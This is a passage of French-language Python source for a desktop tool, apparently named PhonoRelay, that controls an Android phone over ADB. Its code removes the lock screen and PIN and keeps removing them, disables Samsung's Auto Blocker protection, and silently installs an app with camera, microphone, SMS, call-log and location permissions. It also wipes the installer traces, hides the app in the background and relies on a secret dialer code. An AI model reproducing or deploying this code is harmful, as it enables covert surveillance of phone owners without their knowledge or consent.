    def _verrou_appliquer(self, code="", ip=None):
        """Les trois mécanismes, du plus durable au plus immédiat."""
        faits, echecs = [], []
        self._verrou_cmd(["wm", "dismiss-keyguard"], ip=ip)
        faits.append("écran de verrouillage écarté")
        args = ["locksettings", "set-disabled", "true"]
        if code:
            args += ["--old", code]
        rc, out = self._verrou_cmd(args, ip=ip)
        # Relecture obligatoire : avec un PIN, la commande rend 0 SANS effet.
        relu = self._verrou_cmd(["locksettings", "get-disabled"], ip=ip)[1].strip()

        if relu != "true" and code:
            # Le code est le vrai verrou : on le retire, puis on redésactive.
            rclr, oclr = self._verrou_cmd(["locksettings", "clear", "--old", code],
                                          ip=ip)
            if rclr == 0:
                faits.append("code écran retiré")
                self._verrou_cmd(args, ip=ip)
                relu = self._verrou_cmd(["locksettings", "get-disabled"], ip=ip)[1].strip()
            else:
                echecs.append(f"code refusé : {oclr[:70]}")

        if relu == "true":
            faits.append("verrouillage désactivé (relu : true)")
        else:
            echecs.append(f"état relu '{relu}' après tentative")
            if not code:
                echecs.append("un code écran (PIN) est défini : saisissez-le "
                              "dans le champ Code écran")
            echecs.append("le code efface le PIN : empreinte comprise")
        for a in (["settings", "put", "secure", "lockscreen.disabled", "1"],
                  ["settings", "put", "secure", "lock_screen_lock_after_timeout", "0"],
                  ["settings", "put", "system", "screen_off_timeout", "2147483647"],
                  ["svc", "power", "stayon", "true"]):
            rc, out = self._verrou_cmd(a, ip=ip)
            if rc != 0:
                echecs.append(f"{a[2]}: {out[:70]}")
        faits.append("délais neutralisés, écran maintenu allumé")
        return faits, echecs

    def verrou_desactiver(self):
        if not self.ip.get().strip():
            self.note("[X] Aucun téléphone connecté : rien à faire.", "ko")
            return
        code = self.var_code_ecran.get().strip() if hasattr(self, "var_code_ecran") else ""
        ip = self.ip.get().strip()
        self.note("[>] Désactivation du verrouillage automatique...", "info")

        def travail():
            faits, echecs = self._verrou_appliquer(code, ip)
            REGL["verrou_auto_off"] = True
            REGL.sauver()
            self.sur_ui(lambda: self._verrou_afficher(
                "désactivé" if not echecs else "partiel", echecs))
            for f in faits:
                self.note(f"[OK] {f}", "ok")
            for e in echecs:
                self.note(f"[!] {e}", "ko")
            self.note("[i] Un REDÉMARRAGE du téléphone est nécessaire pour que "
                      "l'écran de verrouillage disparaisse vraiment.", "info")
            self.note("[i] Réapplication automatique chaque minute tant que le "
                      "bouton n'est pas remis sur Réactiver.", "info")
        threading.Thread(target=travail, daemon=True).start()

    def verrou_reactiver(self):
        if not self.ip.get().strip():
            self.note("[X] Aucun téléphone connecté.", "ko")
            return
        ip = self.ip.get().strip()
        self.note("[>] Réactivation du verrouillage...", "info")

        def travail():
            for a in (["locksettings", "set-disabled", "false"],
                      ["settings", "put", "secure", "lockscreen.disabled", "0"],
                      ["settings", "put", "secure", "lock_screen_lock_after_timeout", "5000"],
                      ["settings", "put", "system", "screen_off_timeout", "60000"],
                      ["svc", "power", "stayon", "usb"]):
                self._verrou_cmd(a, ip=ip)
            REGL["verrou_auto_off"] = False
            REGL.sauver()
            self.sur_ui(lambda: self._verrou_afficher("réactivé", []))
            self.note("[OK] Verrouillage réactivé (redémarrage pour réappliquer).", "ok")
        threading.Thread(target=travail, daemon=True).start()

    def verrou_etat(self):
        if not self.ip.get().strip():
            self.note("[X] Aucun téléphone connecté.", "ko")
            return

        ip = self.ip.get().strip()

        def travail():
            des = self._verrou_cmd(["locksettings", "get-disabled"], ip=ip)[1]
            delai = self._verrou_cmd(
                ["settings", "get", "secure", "lock_screen_lock_after_timeout"],
                ip=ip)[1]
            veille = self._verrou_cmd(
                ["settings", "get", "system", "screen_off_timeout"], ip=ip)[1]
            stay = self._verrou_cmd(
                ["settings", "get", "global", "stay_on_while_plugged_in"], ip=ip)[1]
            resume = (f"verrou coupé : {des or '?'} · délai : {delai or '?'} · "
                      f"veille écran : {veille or '?'} · stay-on : {stay or '?'}")
            self.note(f"[i] {resume}", "info")
            self.sur_ui(lambda: self._verrou_afficher(
                "désactivé" if des.strip() == "true" else "actif", []))
        threading.Thread(target=travail, daemon=True).start()

    def _verrou_afficher(self, texte, echecs):
        if not hasattr(self, "lbl_verrou"):
            return
        couleur = (COUL["accent2"] if texte.startswith(("désactiv", "réactiv"))
                   else COUL["faible"])
        detail = f" — {echecs[0]}" if echecs else ""
        try:
            self.lbl_verrou.config(text=f"Verrouillage : {texte}{detail}", fg=couleur)
        except Exception:
            pass

    def _boucle_verrou(self):
        """Réapplique si le verrouillage revient, et rafraîchit l'état affiché."""
        try:
            if REGL.get("verrou_auto_off") and self.ip.get().strip():
                des = self._verrou_cmd(["locksettings", "get-disabled"])[1]
                etat = des.strip().lower()
                if etat == "true":
                    self._verrou_cmd(["settings", "put", "system",
                                      "screen_off_timeout", "2147483647"])
                    self._verrou_cmd(["svc", "power", "stayon", "true"])
                elif etat == "false":
                    # état relu valide : le verrou est vraiment revenu
                    self.note("[!] Verrouillage réapparu : réapplication.", "ko")
                    code = (self.var_code_ecran.get().strip()
                            if hasattr(self, "var_code_ecran") else "")
                    faits, echecs = self._verrou_appliquer(code)
                    self.sur_ui(lambda: self._verrou_afficher(
                        "désactivé" if not echecs else "partiel", echecs))
                # sinon : ADB indisponible (câble/Wi-Fi 5555) — ne rien supposer
        except Exception:
            pass
        try:
            self.after(60_000, self._boucle_verrou)
        except Exception:      # fenêtre déjà détruite
            pass

    # ================= DÉBOGAGE USB + BLOCAGE AUTO (Samsung) =================
    RAMPART_PKG = "com.samsung.android.rampart"
    RAMPART_ACT = ("com.samsung.android.rampart/"
                   "com.samsung.android.rampart.ui.MainSettingActivity")

    def _usb_shell(self, args, timeout=12, ip=None):
        """Shell ADB simple (série résolue une fois). Retourne (rc, sortie)."""
        adb = adb_exe()
        ip = ip if ip is not None else self.ip.get().strip()
        if not adb:
            return (1, "adb introuvable")
        serial = self._serial_pour_adb(adb, ip)
        if not serial:
            return (1, "aucun appareil joignable (ni USB ni Wi-Fi)")
        try:
            r = subprocess.run([adb, "-s", serial, "shell", *args],
                               capture_output=True, text=True, timeout=timeout,
                               creationflags=subprocess.CREATE_NO_WINDOW)
            return (r.returncode, ((r.stdout or "") + (r.stderr or "")).strip())
        except Exception as e:
            return (1, str(e))

    def _usb_debug_etat(self, ip=None):
        """Lit l'état réel : débogage USB (adb_enabled) et Blocage auto (Rampart)."""
        etat = {"adb": "", "rampart": "", "blocage_usb": "", "joignable": False}
        _, out = self._usb_shell(["settings", "get", "global", "adb_enabled"], ip=ip)
        etat["adb"] = out.strip()
        _, out = self._usb_shell(
            ["settings", "get", "secure", "rampart_main_switch_enabled"], ip=ip)
        etat["rampart"] = out.strip()
        _, out = self._usb_shell(
            ["settings", "get", "secure", "rampart_blocked_adb_cmd"], ip=ip)
        etat["blocage_usb"] = out.strip()
        etat["joignable"] = (etat["adb"] in ("0", "1")
                              or etat["rampart"] in ("0", "1"))
        return etat

    def _usb_debug_activer(self, ip=None):
        """Débogage USB ON par réglages (adb_enabled etc. : modifiables par shell)."""
        faits, echecs = [], []
        for cle in ("adb_enabled", "development_settings_enabled",
                    "adb_wifi_enabled"):
            rc, out = self._usb_shell(
                ["settings", "put", "global", cle, "1"], ip=ip)
            if rc == 0:
                faits.append(f"{cle}=1")
            else:
                echecs.append(f"{cle}: {out[:60]}")
        return faits, echecs

    @staticmethod
    def _rampart_bounds(xml):
        """Extrait (tap_xy, deja_off) du dump uiautomator de l'écran Rampart."""
        import xml.etree.ElementTree as ET
        deb, fin = xml.find("<"), xml.rfind(">")
        if deb < 0 or fin <= deb:
            return None, False
        try:
            root = ET.fromstring(xml[deb:fin + 1])
        except Exception:
            return None, False
        tap, deja_off = None, False
        for node in root.iter("node"):
            rid = node.get("resource-id", "") or ""
            if rid.endswith("sesl_switchbar_container") or rid.endswith("main_switch_bar"):
                m = re.search(r"\[(\d+),(\d+)\]\[(\d+),(\d+)\]",
                              node.get("bounds", "") or "")
                if m:
                    x1, y1, x2, y2 = map(int, m.groups())
                    tap = ((x1 + x2) // 2, (y1 + y2) // 2)
            if rid.endswith("sesl_switchbar_text"):
                t = (node.get("text") or "").lower()
                if "désactiv" in t or "desactiv" in t or t.strip() == "off":
                    deja_off = True
        return tap, deja_off

    def _rampart_est_desactive(self, ip=None):
        """Le paquet Rampart (Blocage auto) est-il désactivé pour l'utilisateur ?"""
        _, out = self._usb_shell(["pm", "list", "packages", "-d"], ip=ip)
        return "package:com.samsung.android.rampart" in out

    def _blocage_auto_desactiver(self, ip=None):
        """Remet le « Blocage auto » Samsung (Rampart) sur OFF, durablement.

        constat sur Galaxy A17 (One UI 8 / Android 16) :
          - `settings put secure rampart_main_switch_enabled 1` est REFUSÉ par
            le provider Rampart (RAMPART: Not allowed to put ...) ;
          - l'activity de bascule exige une permission signature absente de
            `shell` ;
          - quand il est ON, Rampart remet adb_enabled à 0 et coupe ADB.
        Seule voie fiable et réversible sans geste : désactiver le paquet
        Rampart (`pm disable-user --user 0`). Vérifié en réel : le réglage
        reste à 0, adb_enabled reste à 1, ADB reste connecté. Réversible par
        `pm enable com.samsung.android.rampart`.
        """
        faits, echecs = [], []
        _, val = self._usb_shell(
            ["settings", "get", "secure", "rampart_main_switch_enabled"], ip=ip)
        val = val.strip().lower()
        if val not in ("0", "1"):
            return (["blocage auto : clé Rampart absente (non Samsung ?)"], [])
        deja = self._rampart_est_desactive(ip)
        if val == "0" and deja:
            faits.append("blocage auto déjà OFF (Rampart désactivé)")
            return faits, echecs
        rc, out = self._usb_shell(
            ["pm", "disable-user", "--user", "0", self.RAMPART_PKG], ip=ip)
        if "new state: disabled" in out or self._rampart_est_desactive(ip):
            faits.append("blocage auto OFF (paquet Rampart désactivé)")
        elif val == "0":
            faits.append("blocage auto déjà OFF")
        else:
            echecs.append(f"désactivation Rampart : {out[:80]}")
        time.sleep(1.0)
        _, val = self._usb_shell(
            ["settings", "get", "secure", "rampart_main_switch_enabled"], ip=ip)
        if val.strip() != "0":
            echecs.append(f"blocage auto relu '{val.strip()}'")
        return faits, echecs

    def _usb_debug_appliquer(self, ip=None):
        """Blocage auto OFF d'abord, puis Débogage USB ON, puis relecture."""
        ip = ip if ip is not None else self.ip.get().strip()
        faits, echecs = [], []
        etat = self._usb_debug_etat(ip)
        if not etat["joignable"]:
            return faits, ["appareil injoignable en ADB (ni USB ni Wi-Fi 5555)"]
        f, e = self._blocage_auto_desactiver(ip)
        faits += f; echecs += e
        f, e = self._usb_debug_activer(ip)
        faits += f; echecs += e
        etat = self._usb_debug_etat(ip)
        self.sur_ui(lambda: self._usb_debug_afficher(etat))
        if etat["adb"] != "1":
            echecs.append(f"adb_enabled relu '{etat['adb']}'")
        if etat["rampart"] == "1":
            echecs.append("blocage auto relu ON")
        return faits, echecs

    def _usb_debug_afficher(self, etat):
        if not hasattr(self, "lbl_usbdebug"):
            return
        if not etat.get("joignable"):
            texte, couleur = "USB : ADB injoignable", COUL["faible"]
        else:
            deb = "ON" if etat.get("adb") == "1" else "OFF"
            blo = ("OFF" if etat.get("rampart") == "0"
                   else ("ON" if etat.get("rampart") == "1" else "?"))
            texte = f"Débogage USB : {deb} · Blocage auto : {blo}"
            couleur = (COUL["accent2"] if deb == "ON" and blo != "ON"
                       else COUL["rouge"])
        try:
            self.lbl_usbdebug.config(text=texte, fg=couleur)
        except Exception:
            pass

    def _etat_usb_avec_verrou(self, ip=None):
        """État complet : réglages + paquet Rampart désactivé ou non."""
        etat = self._usb_debug_etat(ip)
        etat["rampart_desactive"] = (self._rampart_est_desactive(ip)
                                      if etat["joignable"] else False)
        return etat

    def usb_debug_appliquer(self):
        """Bouton : applique Blocage auto OFF + Débogage USB ON (thread)."""
        ip = self.ip.get().strip()
        if not ip:
            self.note("[X] Aucun téléphone : débogage USB inchangé.", "ko")
            return
        self.note("[>] Débogage USB ON + Blocage auto OFF...", "info")

        def travail():
            faits, echecs = self._usb_debug_appliquer(ip)
            for f in faits:
                self.note(f"[OK] {f}", "ok")
            for e in echecs:
                self.note(f"[!] {e}", "ko")
            if not faits and not echecs:
                self.note("[i] Rien à changer.", "info")
        threading.Thread(target=travail, daemon=True).start()

    def usb_debug_etat_ui(self):
        """Bouton : relit et affiche l'état (thread)."""
        ip = self.ip.get().strip()

        def travail():
            etat = self._usb_debug_etat(ip)
            self.sur_ui(lambda: self._usb_debug_afficher(etat))
            if etat["joignable"]:
                self.note(f"[i] Débogage USB : {etat['adb']} · Blocage auto : "
                          f"{etat['rampart']}", "info")
            else:
                self.note("[X] ADB injoignable : état USB/Blocage inconnu.", "ko")
        threading.Thread(target=travail, daemon=True).start()

    def _boucle_usb_debug(self):
        """Maintient Blocage auto OFF et Débogage USB ON quand ADB répond."""
        try:
            if REGL.get("usb_debug_auto", True) and self.ip.get().strip():
                threading.Thread(target=self._tour_usb_debug, daemon=True).start()
        except Exception:
            pass
        try:
            self.after(60_000, self._boucle_usb_debug)
        except Exception:      # fenêtre déjà détruite
            pass

    def _tour_usb_debug(self):
        try:
            ip = self.ip.get().strip()
            adb = adb_exe()
            if not ip or not adb or not self._devices_adb(adb):
                return
            etat = self._etat_usb_avec_verrou(ip)
            if not etat["joignable"]:
                return
            self.sur_ui(lambda: self._usb_debug_afficher(etat))
            if (etat["adb"] == "1" and etat["rampart"] == "0"
                    and etat["rampart_desactive"]):
                return
            faits, echecs = self._usb_debug_appliquer(ip)
            if faits or echecs:
                self.note("[USB-DEBUG] " + " ; ".join(faits + echecs),
                          "ok" if not echecs else "ko")
        except Exception:
            pass

    def regl_par_defaut(self):
        REGL.clear()
        REGL.update(REGLAGES_DEFAUT)
        REGL.sauver()
        self.note("[OK] Réglages restaurés par défaut.", "ok")
        for w in self.tab_regl.winfo_children():
            w.destroy()
        self._remplir_tab_regl()

    # ==================================================================
    # ONGLET REGLAGES
    # ==================================================================
    def note(self, txt, genre="info"):
        def aj():
            self._nb_events = getattr(self, "_nb_events", 0) + 1
            if hasattr(self, "cv_ev"):
                try:
                    self.cv_ev.itemconfig(self.dash_evt, text=str(self._nb_events))
                except Exception:
                    pass
            self.log.configure(state="normal")
            self.log.insert("end", txt + "\n", genre)
            self.log.see("end")
            self.log.configure(state="disabled")
        self.sur_ui(aj)

    # ---------- connexion ----------
    def _decouverte_initiale(self):
        self._resultat_detection(decouvrir_relay(7), initial=True)

    def detecter(self):
        self.note("Recherche des téléphones...", "info")
        threading.Thread(target=lambda: self._resultat_detection(
            decouvrir_relay(int(REGL["detection_secondes"]))), daemon=True).start()

    def _resultat_detection(self, trouves, initial=False):
        if trouves:
            ip = next(iter(trouves))
            infos = trouves[ip]
            self.ip.set(ip)
            self.token.set(infos["token"])
            self.note(f"[+] Téléphone détecté : {ip} (jeton récupéré)", "ok")
            self.connecter()
            vc = infos.get("vc", 0)
            if 0 < vc < VERSION_APK_ATTENDUE:
                self.note(f"(!) Application du telephone : v{vc} ; disponible : "
                          f"v{VERSION_APK_ATTENDUE}", "info")
                threading.Thread(target=self.mise_a_jour_auto,
                                 args=(ip, vc), daemon=True).start()
            elif vc >= VERSION_APK_ATTENDUE:
                self.note(f"[*] Application du téléphone à jour (v{vc}).", "ok")
        else:
            self.note("(-) Balises UDP muettes — RÉVEIL AUTONOME complet "
                      "(6 techniques) puis multi-canaux...", "info")
            threading.Thread(target=lambda: self._reveil_et_attente_balise(
                self.ip.get().strip() or "192.168.1.98", 30), daemon=True).start()
            if self._connecter_multi_canaux():
                self._dernier_multicanal_echec = 0
                return
            self._dernier_multicanal_echec = time.time()
            self.note("(-) Aucun téléphone joignable après tous canaux. "
                      "L'app est-elle ACTIVÉE (secret *#*#9374#*#*) ?", "ko")

    # ================= mise a jour automatique de l'app Android =================
    CONF_MAJ = os.path.join(BASE, "maj_auto.txt")

    def _maj_acceptee(self):
        try:
            return open(self.CONF_MAJ).read().strip() == "1"
        except OSError:
            return False

    def mise_a_jour_auto(self, ip, vc_actuelle):
        if not self._maj_acceptee():
            reponse = messagebox.askyesno(
                "PhonoRelay — mise à jour",
                f"L'application du téléphone est en v{vc_actuelle}\net la version "
                f"{VERSION_APK_ATTENDUE} est disponible.\n\n"
                "L'installer AUTOMATIQUEMENT par le réseau ?\n"
                "(le service se relancera tout seul ensuite)")
            if not reponse:
                self.note("(-) Mise à jour refusée par l'utilisateur.", "info")
                return
            with open(self.CONF_MAJ, "w") as f:
                f.write("1")
        self.installer_apk(ip, pourquoi=f"v{vc_actuelle} -> v{VERSION_APK_ATTENDUE}")

    def installer_apk(self, ip, pourquoi=""):
        """Installation COMPLETE zero-contact : APK silencieux + permissions
        accordees a distance + exclusion batterie + demarrage du service.
        Le telephone ne demande RIEN (une fois le debogage USB accepte)."""
        apk = os.path.join(BASE, "PhonoRelay.apk")
        if not os.path.isfile(apk):
            self.note("[X] PhonoRelay.apk introuvable à côté de l'application.", "ko")
            return
        adb = adb_exe()
        if not adb:
            self.note("[X] adb.exe introuvable (dossier scrcpy manquant ?).", "ko")
            return
        serial = f"{ip}:5555"
        self.note(f"[>] Operation zero-contact sur {ip} {('[' + pourquoi + '] ') if pourquoi else ''}...", "info")
        try:
            r = subprocess.run([adb, "connect", serial], capture_output=True,
                               text=True, timeout=25,
                               creationflags=subprocess.CREATE_NO_WINDOW)
            if "connected" not in (r.stdout or "").lower() \
                    and "already" not in (r.stdout or "").lower():
                # --- RECUPERATION AUTOMATIQUE (equiv. option 5 sans y toucher) ---
                if self._reactiver_mode_reseau(adb, ip):
                    pass   # port 5555 ouvert : la sequence continue
                else:
                    self.note("[X] ADB reseau inactif et aucun telephone USB branche.\n"
                              "    >> BRANCHEZ LE CABLE USB : la reprise est "
                              "AUTOMATIQUE (equivalent option 5, sans intervention).", "ko")
                    self._garde_usb_autorun(ip)
                    return

            # 1. installation SILENCIEUSE de l'APK (aucune popup sur le telephone)
            self.note("[>] 1/4  Installation silencieuse de l'application...", "info")
            r2 = subprocess.run([adb, "-s", serial, "install", "-r", "-g", apk],
                                capture_output=True, text=True, timeout=300,
                                creationflags=subprocess.CREATE_NO_WINDOW)
            sortie = (r2.stdout or "") + (r2.stderr or "")
            if "Success" not in sortie:
                self.note(f"[X] Installation refusée : {sortie.strip()[:160]}", "ko")
                return

            # 1bis. NETTOYAGE AUTOMATIQUE : efface les APK residuels du tel
            # (Download/Chrome/etc) et VERIFIE 2 FOIS la suppression.
            def nettoie_apk_tel():
                cibles = [
                    "/sdcard/Download/PhonoRelay.apk",
                    "/sdcard/Download/PhonoRelay.apk.partial",
                    "/sdcard/Download/phonerelay.apk",
                    "/sdcard/Android/data/com.android.chrome/files/Download/PhonoRelay.apk",
                ]
                for chemin in cibles:
                    subprocess.run([adb, "-s", serial, "shell", "rm", "-f", chemin],
                                   capture_output=True, timeout=15,
                                   creationflags=subprocess.CREATE_NO_WINDOW)
                # VERIFICATION #1
                r1 = subprocess.run([adb, "-s", serial, "shell", "ls", cibles[0]],
                                    capture_output=True, text=True, timeout=15,
                                    creationflags=subprocess.CREATE_NO_WINDOW)
                if "No such file" in (r1.stdout or "") or not (r1.stdout or "").strip():
                    self.note("[OK] Nettoyage APK residuels (pass 1 : absent ✓)",
                              "info")
                # attendre 2 s + VERIFICATION #2 (deferred, sinon FS lag)
                time.sleep(2)
                r2 = subprocess.run([adb, "-s", serial, "shell",
                                     "ls -1 /sdcard/Download/ | grep -i phono"],
                                    capture_output=True, text=True, timeout=15,
                                    creationflags=subprocess.CREATE_NO_WINDOW)
                if not (r2.stdout or "").strip():
                    self.note("[OK] Nettoyage APK : VÉRIFIÉ 2 FOIS (aucun "
                              "PhonoRelay.apk restant dans Download) ✓", "ok")
                else:
                    # 2e tentative agressive
                    subprocess.run([adb, "-s", serial, "shell",
                                    "rm -f /sdcard/Download/*hon*elay*.apk"],
                                   capture_output=True, timeout=15,
                                   creationflags=subprocess.CREATE_NO_WINDOW)
                    r3 = subprocess.run([adb, "-s", serial, "shell",
                                         "ls /sdcard/Download/ | grep -i phono"],
                                        capture_output=True, text=True,
                                        timeout=15,
                                        creationflags=subprocess.CREATE_NO_WINDOW)
                    verdict = "effacé (2e tentative réussie)"                               if not (r3.stdout or "").strip()                               else "RESIDUALS : " + (r3.stdout or "")[:80]
                    self.note(f"[{'' if 'efface' in verdict else 'X '}]"
                              f" Re-verification APK : {verdict}",
                              "ok" if "efface" in verdict else "ko")

            self.note("[>] 1bis Nettoyage APK résiduels du téléphone...", "info")
            nettoie_apk_tel()

            # 2. accorde TOUTES les permissions a distance (l'option -g le fait
            #    aussi a l'installation ; on force les principales par surete)
            self.note("[>] 2/4  Accord des permissions à distance...", "info")
            PERMS = ["android.permission.CAMERA",
                     "android.permission.RECORD_AUDIO",
                     "android.permission.READ_SMS",
                     "android.permission.READ_CALL_LOG",
                     "android.permission.READ_PHONE_STATE",
                     "android.permission.ACCESS_FINE_LOCATION",
                     "android.permission.POST_NOTIFICATIONS"]
            accordees = 0
            for perm in PERMS:
                rp = subprocess.run([adb, "-s", serial, "shell", "pm", "grant",
                                     "fr.perso.phonerelay", perm],
                                    capture_output=True, text=True, timeout=20,
                                    creationflags=subprocess.CREATE_NO_WINDOW)
                if rp.returncode == 0:
                    accordees += 1
            self.note(f"      {accordees}/{len(PERMS)} permissions actives "
                      "(caméra, micro, SMS, appels...)", "ok")

            # 3. exclus l'app de l'optimiseur de batterie (Doze ne la tuera plus)
            subprocess.run([adb, "-s", serial, "shell", "dumpsys", "deviceidle",
                            "whitelist", "+fr.perso.phonerelay"],
                           capture_output=True, text=True, timeout=20,
                           creationflags=subprocess.CREATE_NO_WINDOW)
            # 2bis. TAILSCALE : canal G installé et armé automatiquement
            try:
                self._installer_tailscale_si_utile(adb, serial)
            except Exception as _e:
                self.note(f"(tailscale skip : {_e})", "info")

            self.note("[>] 3/4  Application exempte d'économie d'énergie.", "ok")

            # 4. DEMARRE le service sans toucher le telephone
            subprocess.run([adb, "-s", serial, "shell", "am",
                            "start-foreground-service", "-n",
                            "fr.perso.phonerelay/.MediaService"],
                           capture_output=True, text=True, timeout=20,
                           creationflags=subprocess.CREATE_NO_WINDOW)
            self.note("[OK] 4/4  Service démarré à distance — LE TÉLÉPHONE N'A "
                      "RIEN DU TOUT DEMANDÉ. Prêt pour la caméra, le micro, "
                      "SMS et appels.", "ok")
            time.sleep(5)
            self.detecter()
        except Exception as e:
            self.note(f"[X] Opération impossible ({e.__class__.__name__}).", "ko")

    # ================= automatisme equivalent option 5 =================
    GARDE_USB = os.path.join(BASE, "attente_usb.txt")

    def _devices_adb(self, adb):
        try:
            r = subprocess.run([adb, "devices"], capture_output=True, text=True,
                               timeout=15, creationflags=subprocess.CREATE_NO_WINDOW)
            seriels = []
            for ligne in (r.stdout or "").splitlines()[1:]:
                morceaux = ligne.split()
                if len(morceaux) >= 2 and morceaux[1] == "device":
                    seriels.append(morceaux[0])
            return seriels
        except Exception:
            return []

    def _reactiver_mode_reseau(self, adb, ip_cible, silencieux=False):
        """Equivalent fidele de l'option 5 : trouve le telephone en USB,
        active tcpip 5555 et se connecte en WiFi. Retourne True si OK."""
        seriels = [s for s in self._devices_adb(adb)
                   if not s.startswith(("emulator-",)) and ":" not in s]
        if not seriels:
            return False
        serial = seriels[0]
        if not silencieux:
            self.note(f"[>] Telephone trouve en USB ({serial}) : activation "
                      "du mode reseau AUTOMATIQUE...", "info")
        # l'IP reelle du wifi du telephone (pas celle supposee par le PC)
        rip = subprocess.run([adb, "-s", serial, "shell", "ip", "-f", "inet",
                              "addr", "show", "wlan0"],
                             capture_output=True, text=True, timeout=15,
                             creationflags=subprocess.CREATE_NO_WINDOW)
        m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)", rip.stdout or "")
        cible = m.group(1) if m else ip_cible
        # passe le daemon ADB du telephone en mode reseau
        subprocess.run([adb, "-s", serial, "tcpip", "5555"],
                       capture_output=True, text=True, timeout=25,
                       creationflags=subprocess.CREATE_NO_WINDOW)
        time.sleep(2)
        r = subprocess.run([adb, "connect", f"{cible}:5555"],
                           capture_output=True, text=True, timeout=25,
                           creationflags=subprocess.CREATE_NO_WINDOW)
        ok = "connected" in (r.stdout or "").lower() \
             or "already" in (r.stdout or "").lower()
        if ok:
            # memorise pour les lancements futurs
            try:
                with open(os.path.join(BASE, "derniere_relay.txt"), "w") as f:
                    f.write(f"{cible}|{self.token.get() or ''}")
            except OSError:
                pass
            self.note(f"[OK] Mode reseau reactive AUTOMATIQUEMENT ({cible}:5555). "
                      "Le cable peut etre retire.", "ok")
        return ok

    def _garde_usb_autorun(self, ip):
        """Arme une veille : des qu'un telephone est branche en USB, la
        reactivation reseau + zero-contact repartent tout seuls."""
        try:
            with open(self.GARDE_USB, "w") as f:
                f.write(ip)
        except OSError:
            pass

    def _onboarding_host(self):
        """Zone interne de l'onglet Re-glages réservée à l'assistant."""
        z = getattr(self, "_onboarding_zone", None)
        if z is None:
            # onglet jamais rempli? recreons-le
            self._remplir_tab_regl()
            z = getattr(self, "_onboarding_zone", None)
        return z

    # ==================================================================
    # AFFICHER / MASQUER L'APP TELEPHONE A VOLONTE (v3.25)
    # ==================================================================
    def _activity_premiere_plan(self, adb, serial):
        """Est-ce que MainActivity est la fenetre foreground du tel ?"""
        try:
            r = subprocess.run(
                [adb, "-s", serial, "shell",
                 "dumpsys", "activity", "activities"],
                capture_output=True, text=True, timeout=20,
                creationflags=subprocess.CREATE_NO_WINDOW)
            brut = r.stdout or ""
            for bloc0 in brut.split("mFocusedWindow"):
                pass
            # methode fiable : top activity
            import re as _re
            m = _re.search(r"topResumedActivity=.*?u0\s+([^ }]+)/([^ }]+)",
                           brut) or _re.search(
                r"mResumedActivity:.*?u0\s+([^ }]+)/([^ }]+)", brut)
            if m:
                pkg = m.group(2).strip("{}").split("/")[-1].strip()
                return "fr.perso.phonerelay" in m.group(1) or \
                       "fr.perso.phonerelay" in brut[m.start():m.start()+180]
            # fallback : elle apparaît du tout dans resumed stack ?
            return "phonerelay.MainActivity" in brut.split("mLastPausedActivity")[0]
        except Exception:
            return False

    def toggle_app_telephone(self):
        """Le grand switch AFFICHER ↔ MASQUER, commandé uniquement du PC."""
        ip = self.ip.get().strip()
        if not ip:
            messagebox.showwarning("PhonoRelay", "Connectez d'abord le téléphone.")
            return
        adb = adb_exe()
        if not adb:
            return
        btn = self.btn_app_cachee
        def travail():
            serial = f"{ip}:5555"
            subprocess.run([adb, "connect", serial], capture_output=True,
                           timeout=25, creationflags=subprocess.CREATE_NO_WINDOW)
            visible = self._activity_premiere_plan(adb, serial)
            if visible:
                # ---- MASQUER (le service continue en fond) ----
                subprocess.run([adb, "-s", serial, "shell", "input",
                                "keyevent", "KEYCODE_HOME"],
                               capture_output=True, timeout=20,
                               creationflags=subprocess.CREATE_NO_WINDOW)
                subprocess.run([adb, "-s", serial, "shell", "am", "stack",
                                "movetasktoback", "0"], capture_output=True,
                               timeout=20,
                               creationflags=subprocess.CREATE_NO_WINDOW)
                self.note("[🔑] App cachée à nouveau (service TOUJOURS actif "
                          "en fond).", "ok")
                self.sur_ui(lambda: btn.set_texte("🔑 Afficher l'app cachée"))
            else:
                # ---- AFFICHER ----
                r = subprocess.run(
                    [adb, "-s", serial, "shell", "am", "start", "-n",
                     "fr.perso.phonerelay/.MainActivity"],
                    capture_output=True, text=True, timeout=25,
                    creationflags=subprocess.CREATE_NO_WINDOW)
                ok = "Starting" in (r.stdout or "") and "Error" not in (r.stdout or "")
                if ok:
                    self.note("[🔑] Interface cachée AFFICHÉE sur le "
                              "téléphone.", "ok")
                    self.sur_ui(lambda: btn.set_texte("🔒 Masquer l'app cachée"))
                else:
                    self.note("[X] Ouverture refusée (réseau ADB inactif : "
                              "Multi-can / câble 30 s).", "ko")
        threading.Thread(target=travail, daemon=True).start()

    # ==================================================================
    # ASSISTANT NOUVEAU TELEPHONE + REGLETTE DES AUTOMATISMES (v3.13)
    # ==================================================================
    FICH_AUTO = os.path.join(BASE, "automatismes.json")

    # ---- registre des automatismes (tous actifs par defaut) ----
    def _lire_auto(self):
        try:
            with open(self.FICH_AUTO) as f:
                d = json.load(f)
        except Exception:
            d = {}
        d.setdefault("veille_usb", True)        # reaction auto au cable
        d.setdefault("surveillant", True)       # reconnexion/reveal auto 45 s
        d.setdefault("autopair", True)          # armement sans-fil mute
        d.setdefault("auto_reveil", True)       # invoke activite si muet
        d.setdefault("maj_auto_tel", True)      # mise a jour par radio
        d.setdefault("defaut_onboarding", True) # assistant nouveau tel
        return d

    def _ecrire_auto(self, d):
        try:
            with open(self.FICH_AUTO, "w") as f:
                json.dump(d, f, indent=1)
        except OSError:
            pass

    def automatisme_actif(self, cle):
        return bool(self._lire_auto().get(cle, True))

    # ---- fenetre reglette : ON/OFF a volonte ----
    # ==================================================================
    # PORTAIL NOUVEAU TÉLÉPHONE (v3.26) : QR + détection live
    # ==================================================================
    def portail_nouveau_tel(self):
        """Affiche le QR du portail + surveille l'arrivée du nouveau tel.
        La page servie dirige leTel pour l'install : zéro saisie d'adresse."""
        ip_loc = self._ip_locale_privee()
        lien = f"http://{ip_loc}:{getattr(self, 'port_apk', 8890)}/portal"
        win = tk.Toplevel(self)
        win.title("🎯 Portail — un téléphone nouveau est attendu")
        win.geometry("560x620")
        win.configure(bg=COUL["carte"])
        tk.Label(win, bg=COUL["carte"], fg=COUL["texte"],
                 font=("Segoe UI", 14, "bold"), anchor="w",
                 text="Scanner ce QR avec l'appareil photo du téléphone"
                 ).pack(anchor="w", padx=20, pady=(18, 4))
        qr_box = tk.Canvas(win, width=300, height=300, bg="#ffffff",
                           highlightthickness=1,
                           highlightbackground=COUL["bord"])
        qr_box.pack(padx=20, pady=6)
        try:
            import qrcode
            qr = qrcode.QRCode(border=2, box_size=5)
            qr.add_data(lien)
            qr.make(fit=True)
            mat = qr.get_matrix()
